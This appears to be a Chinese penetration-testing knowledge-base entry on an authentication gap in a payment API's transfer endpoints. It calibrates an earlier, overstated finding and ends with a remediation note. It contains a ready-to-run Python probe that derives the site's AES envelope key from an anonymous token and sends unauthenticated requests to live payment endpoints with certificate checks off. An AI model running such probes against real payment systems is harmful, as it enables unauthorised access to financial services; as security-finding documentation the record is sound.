# 同族 /hall/api finance-center `pay/` 组：identity middleware 挂载例外两叶 + 「订单不存在」判据校准

> 实测实例：task#246 / finding_id=3836，siteCode 2958（`/hall/api` api_domain，CDN 前置）。
> **本条主体是阴性收口 / 判据校准**：真正站得住的结论只有一条 —— 「这两叶没挂身份中间件」；
> 原报告把 71B「订单不存在」推为「零凭据订单存在性 oracle」，该推论已被同族两个已验证实例证否（§6）。

---

## 0. 一句话结论

零凭据 A 态（`token` / `Token` / `UserId` 头整字段删除、body 仅空对象 `{}`）下：

| 叶 | 响应 | 归属 |
|---|---|---|
| `POST /hall/api/finance/pay/transferCancelV2` | `200 / 71B` `{"errorCode":41050,"code":0,"msg":"订单不存在","time":...}` | **业务 handler**（穿过身份门） |
| `POST /hall/api/finance/pay/transferConfirmV2` | `200 / 71B` 同上（归一化 time 后逐字节同形） | **业务 handler**（穿过身份门） |
| `POST /hall/api/finance/pay/offlineOrderV4`（同 bundle 语句紧邻声明的兄弟写叶） | `200 / 95B` `{"errorCode":41050,"code":0,"msg":"您的账号无权限，请联系客服"}` | **identity middleware 门内** |
| `POST /hall/api/finance/pay/payCategoryChannelList` | `200 / 95B` 同上门 | **identity middleware 门内** |
| `POST /hall/api/finance/pay/qaRnd<随机>`（未注册 action） | `404 / 9B` 纯文本 `Not Found`，无任何 `x-env-*` 头 | 网关层 |

⇒ 同前缀 / 同 method / 同模块内，门是**按 action 白名单逐叶挂载**的，这两叶被漏掉。
修复口径是**补中间件白名单**，不是改密钥、不是改订单校验。

⚠ 但 **`71B「订单不存在」≠「该单号真实存在」**，不能当存在性 oracle 用，理由见 §5–§6。

---

## 1. 前置条件

- 同后端 `/hall/api` 网关（真叶响应带 `X-Env-Go-Biz-Finance-Center: 0`）；
  **不要打主站前端域**：`<主站>/hall/api/*` 回 SPA 404 / 310B，是本族最常见的全表假阴性。
- 零账号 / 零 Cookie / 零 Authorization。
- `token`、`Token`、`UserId` 头要**整字段删除**——不填空串、不填随机值（随机假 token 会被网关 41009 拦）。
- 唯一材料：`GET /hall/api/gohal/getSysInfo` 匿名下发的**静态 guest token**，只用于本地派生 chipher 密钥，**不是身份凭据**。
- 必须直连：`requests.Session().trust_env=False` 或 `curl --noproxy '*'`。
  走平台录制代理是本族第一假阴性来源（TLS EOF / 改写响应 / 443 直接不通）。
- `python3` + `pycryptodome` + `requests`；**串行 ≥1.6s**；单叶最多 2 发（首打 + 复打）。

---

## 2. 信封配方（chipher）

```
k1  = md5(guest_token + md5(guest_token))[2:18]        # 16 字符 ASCII
IV  = "5421698523412578"                                # 全族固定
alg = AES-128-CBC / ZeroPadding
body= base64( AES(k1, IV, json_bytes) )
头  = siteCode:<sc>  currency:CNY  language:zh
      x-data-mode: chipher  content-type: text/plain  x-version: 7.6.14
```

响应体同样是这份 AES 加密，解出来才是 JSON；**判定必须按解密后的明文字节数+文案**，不要只解 HTTP 状态码（本族 HTTP 几乎恒 200）。
`guest_token` 现场现取，`k1` 现场现算，**不要抄历史值**（站点级 token 可能轮换）。

---

## 3. 判据表（换站点必须重新标定）

| 观测 | 含义 |
|---|---|
| `404 / 9B` `Not Found`，无 `x-env-*` 头 | action 未注册 / 打错前缀 —— **负对照必做**，用来排除「网关通配 200」 |
| `200 / 95B` 「您的账号无权限，请联系客服」 | 命中 `pay/` 组 **identity middleware**，门在 body 解析之前 |
| `200 / 71B` 「订单不存在」 | 已穿过身份门，进入业务 handler，且该 handler 未按此单号查到记录 |
| `200 / 97B` 「解析包异常(error : …)」 | 信封解密成功但 DTO 反序列化失败（字段类型不符）——**证明字段真进了服务端解析** |
| `41009` / 随机假 token 被拦 | 说明不该伪造 token，应**整字段删除** |

字节数（95B / 71B / 97B / 404+9B）随 siteCode 与前端构建漂移，**只作同站点内的相对判据**。

---

## 4. 探针脚本（可直接跑）

```python
#!/usr/bin/env python3
# 同族 /hall/api finance-center pay/ 组「门位挂载例外」标定 + 判据校准
# 铁律：只发空对象 {} 与类型错误值（数字型），绝不提交任何真实 orderNo / transferId / 金额
import base64, hashlib, json, sys, time
import requests
from Crypto.Cipher import AES

API = sys.argv[1] if len(sys.argv) > 1 else "https://<api_domain>"
SC  = sys.argv[2] if len(sys.argv) > 2 else "2958"
IV  = b"5421698523412578"

s = requests.Session()
s.trust_env = False          # 必须直连，走代理 = 假阴性
s.verify = False             # 证书链在许多 CDN 前置站点上不完整

def get_token():
    r = s.get(f"{API}/hall/api/gohal/getSysInfo",
              params={"siteCode": SC, "currency": "CNY",
                      "language": "zh", "platformType": "web"},
              headers={"x-data-mode": "plain",
                       "User-Agent": "Mozilla/5.0"}, timeout=20)
    return r.json()["data"]["token"]

TOK = get_token()
K1  = hashlib.md5((TOK + hashlib.md5(TOK.encode()).hexdigest()).encode()).hexdigest()[2:18].encode()

def enc(obj):
    raw = json.dumps(obj, separators=(",", ":")).encode()
    if len(raw) % 16:
        raw += b"\x00" * (16 - len(raw) % 16)      # ZeroPadding
    return base64.b64encode(AES.new(K1, AES.MODE_CBC, IV).encrypt(raw)).decode()

def dec(b64):
    raw = AES.new(K1, AES.MODE_CBC, IV).decrypt(base64.b64decode(b64))
    return raw.rstrip(b"\x00").decode("utf-8", "replace")

HDR = {"siteCode": SC, "currency": "CNY", "language": "zh",
       "x-data-mode": "chipher", "content-type": "text/plain",
       "x-version": "7.6.14", "User-Agent": "Mozilla/5.0"}

def fire(action, obj=None):
    obj = {} if obj is None else obj
    r = s.post(f"{API}/hall/api/finance/pay/{action}",
               data=enc(obj), headers=HDR, timeout=20)
    env = r.headers.get("X-Env-Go-Biz-Finance-Center") or r.headers.get("x-env-go-biz-finance-center")
    try:
        body = dec(r.text)
    except Exception:
        body = r.text
    print(f"[{action:<26}] {r.status_code}/{len(r.content)}B env={env} :: {body[:160]}")
    time.sleep(1.6)
    return r.status_code, len(r.content), env, body

if __name__ == "__main__":
    fire("qaRnd" + "138051zz")        # ① 负对照：期望 404/9B "Not Found"，无 env 头
    fire("payCategoryChannelList")    # ② 正对照：期望 200/95B 您的账号无权限
    fire("offlineOrderV4")            # ② 正对照（同 bundle 兄弟写叶）：期望 200/95B
    fire("transferCancelV2")          # ③ 被测叶：200/71B 订单不存在 ⇒ 穿门
    fire("transferConfirmV2")         # ③ 被测叶：200/71B
    fire("transferCancelV2", {"orderNo": 12345})   # ④ 单变量：期望 200/97B 解析包异常
    fire("transferCancelV2")          # ⑤ 复打：应与 ③ 逐字节同形（忽略 time）
```

---

## 5. 为什么 71B 不能当订单存在性 oracle

三步反证，缺一不可：

1. **字段进 DTO ≠ 进库查询**：`{"orderNo":12345}`（数字型）→ 97B「解析包异常」只证明反序列化阶段消费了该字段；
   换成字符串 `"1"` 立刻回到 71B。从「类型解析成功」推不出「查了库」。
2. **同族同叶的真实单号对照已做，结果同档**：siteCode 2530 先零凭据建单、再用 `GET /pay/form/{sc}/{orderNo}` 证明单号真实落库（21.9KB 模板），
   然后 `POST /hall/api/finance/pay/transferConfirmV2 {"orderNo":"<真实单号>"}` → **仍 200/71B**，与 `{}` 逐字节同档（kb#29354）。
   ⇒ 该叶在有/无单号时响应不变 = 不按客户端单号查库。
3. **同族撤单三叶对真实待支付单同样全 41050 且零写副作用**：siteCode 2860 三叶均 `Order does not exist`（76B/76B/82B），
   事后 `orderInfo` 的 `status/payedtime/notifyTime` 与 `claim/userInfo`、`withdrawInfoV3` 全部逐字段不变（kb#27963）。

**因此**：71B 的正确读法是「身份门被绕过、handler 可达」，**不是**「该订单存在」。
真要做订单存在性，用读叶：`orderInfo`（snake_case `order_no`）/ `orderInfoV2` / `orderListV4`。

---

## 6. 关联条目

- **kb#29354**（`paycenter-transferconfirmv2-no-orderlookup-zero-cred-closed`，negative）：siteCode 2530，真实落库单号 vs `{}` 逐字节同档 → 本叶不查库。**这是本条 oracle 结论的直接反证。**
- **kb#27963**（`hall-api-finance-cancel-leaves-41050-order-not-exist-negativ`，negative）：siteCode 2860，撤单三叶全阴性 + 零写副作用 + 「41050 不能当存在性 oracle」。
- **kb#729**（`finance-pay-prefix-middleware-41050-gate`，negative）：判据「带 `pay/` 段的 POST 共用 middleware 41050『您的账号无权限』」——**本条给出该判据的例外**，不要反过来当成「整组无门」。
- **kb#598**（siteCode 3723 certify 门位挂载不一致）：同型「门位逐 action 挂载、存在不一致」的另一实例，可对照取证手法。

---

## 7. 失败 / 假阴性常见原因

1. **走代理**：`--noproxy '*'` / `trust_env=False` 是硬要求；经录制代理多为 TLS EOF 或响应被改写。
2. **打主站前端域**：`<主站>/hall/api/*` → SPA 404/310B，会误判「全族不存在」。
3. **token 头填了随机值**：被 41009 挡在网关，看不到真实门档；本族 A 态要求**整字段删除**。
4. **只填 `siteCode` 而 currency 缺失**：最小必需标识是 `siteCode`（须与 vhost 匹配）+ `currency`。
5. **只用 HTTP 状态码判定**：本族 HTTP 几乎恒 200，必须解密后按**字节数 + 中文文案**分档。
6. **换站点直接套 95B/71B/97B**：字节数随构建漂移，先跑 §4 的 ①②两步重新标定。
7. **不做负对照**：没有 `404/9B Not Found` 基线时，任何 200 都不能排除「网关通配」。

---

## 8. 证伪条件（触发即重开）

1. 带**真实已存在**单号时，该叶返回与空对象**不同**的分支（例如 code:1 / 具体金额 / 状态字段）⇒ oracle 结论复活，立即升级并核对；
2. `offlineOrderV4` 或 `payCategoryChannelList` 在某 body 下也回 71B「订单不存在」⇒ 「pay/ 组身份门」判据被推翻，§0 的对照失效；
3. 两叶响应变 `403` 或纯文本 `Not Found` ⇒ 门已补齐或 action 未挂载（本条观测不再适用）；
4. 出现任何订单状态变更 / 金额或主体字段回吐 ⇒ 立刻停投并升级。